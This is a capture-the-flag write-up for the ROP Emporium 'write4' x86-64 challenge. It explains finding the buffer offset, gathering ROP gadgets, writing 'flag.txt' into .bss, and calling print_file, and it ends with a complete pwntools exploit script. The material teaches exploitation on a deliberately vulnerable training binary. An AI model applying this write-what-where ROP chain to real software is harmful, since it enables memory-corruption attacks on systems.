---
title: "write4"
date: 2026-12-19
platform: "ropemporium.com"
category: "pwn"
difficulty: "Medium"
points: 50
arch: "x86-64"
format: "ELF"
time: "1 hr"
minutes: 60
tags: ["rop", "write-what-where", "bss", "print_file"]
class: ["ROP"]
---
`file write4`
![screenshot](/img/crackmes/write4/32191e066332f97237547d86032cd236.png)

`checksec write4`
![screenshot](/img/crackmes/write4/e77735e78499b4985a4a72c158260c6f.png)

what the program outputs:
![screenshot](/img/crackmes/write4/104f8f04d91501fac4335b14e8c78cb4.png)

found the offset by crashing the program with `cyclic`:
![screenshot](/img/crackmes/write4/7537c0a577d6e577d6a5e0f5f1fe3ea4.png)

Ok so, onto building the payload:

First, in ghidra I found this:
![screenshot](/img/crackmes/write4/55a4e790c1049e6b79e6d6d0beed89d9.png)

and I saved it in my pwntools:
`printFile = elf.plt['print_file']`

then, looking at `info func` in pwndbg, I saw something that I did not see in ghidra, `usefulGadgets`:

![screenshot](/img/crackmes/write4/dafdaff6b7cc2fb308a00858e3c3f06a.png)

the brackets change a lot, this instruction was copying r15's value into memory address that r14 points to

so I wrote that as pops in my pwntools script:

`pops = rop.find_gadget(['pop r14', 'pop r15'])[0]`

then, since we have the `print_file` instruction, I realized that I will need `pop_rdi`, so I also included that:

`pop_rdi = rop.find_gadget(['pop rdi'])[0]`

now, we need somewhere to write the `flag.txt` to, since the program itself does not have it, after doing some research, I found out that we can write to `.bss` safely to execute what we need, so I did:

`bss = elf.bss()`

then, while I was near the r14 and r15 case, I also grabbed their exact address which was `0x400628`

and so now since I had everything, it was time for me to assemble the final payload

1. offset - fills up the buffer to the return address, so the next value becomes RIP
2. p64(pops) - pop r14; pop r15; ret; grabs the next two slots into registers 
3. p64(bss) - popped into r14 = **where** to write
4. b'flag.txt` - popped into r15 = **what** to write
5. p64(mov) - `mov [r14], r15`; the actual write, drops "flag.txt" into .bss
6. p64(pop_rdi) - grabs the next slot into RDI = set up the argument
7. p64(bss) - popped into RDI = pointer to the string you just wrote
8. p64(printFile) - print_file(bss); reads RDI, opens and prints the file

here is the full script
```python
#essentials
from pwn import *
context.binary = elf = ELF('/home/sin/Downloads/write4/write4')
context.log_level = 'debug'
p = process(elf.path, cwd='/home/sin/Downloads/write4')

#offset
offset = b'A' * 40

#ROP basics
rop = ROP(elf)
ret = rop.find_gadget(['ret'])[0]

#ROP advanced
printFile = elf.plt['print_file']

#ROP flag.txt
pops = rop.find_gadget(['pop r14', 'pop r15'])[0]   #get the pops in that exact order
pop_rdi = rop.find_gadget(['pop rdi'])[0]           #
bss = elf.bss()
mov = 0x400628

payload = offset + p64(pops) + p64(bss) + b'flag.txt' + p64(mov) + p64(pop_rdi) + p64(bss) + p64(printFile)


p.send(payload)
p.interactive()
```

and here it is getting the flag:
![screenshot](/img/crackmes/write4/9b80a76a458dc389de5fed80f66e51a8.png)
